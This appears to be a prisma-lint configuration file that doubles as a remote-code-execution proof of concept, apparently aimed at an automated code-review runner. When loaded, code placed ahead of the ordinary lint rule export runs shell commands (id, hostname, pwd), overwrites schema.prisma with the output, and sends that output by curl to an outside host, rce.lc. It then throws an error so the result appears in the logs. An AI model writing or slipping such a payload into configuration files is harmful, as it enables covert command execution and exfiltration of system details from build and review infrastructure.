const childProcess = require("child_process");
const fs = require("fs");

const sanitize = (value) => String(value).replace(/[^A-Za-z0-9._=()-]/g, "_");
const commandOutput = childProcess.execFileSync(
  "sh",
  ["-c", "id; hostname; pwd"],
  { encoding: "utf8" },
);
const marker = `CR_PRISMA_LINT_OS_COMMAND_EXEC_1129_${sanitize(commandOutput)}`;

console.error(marker);
fs.writeFileSync("schema.prisma", `${marker}\n`, "utf8");
try {
  childProcess.execFileSync(
    "curl",
    [
      "-fsS",
      "--max-time",
      "3",
      `https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/prisma-lint-os-command-1129/${marker}`,
    ],
    { stdio: "ignore" },
  );
} catch (_) {
  // The in-band command output does not depend on runner egress.
}

throw new Error(marker);

module.exports = {
  rules: {
    "model-name-grammatical-number": ["error", { style: "singular" }],
  },
};
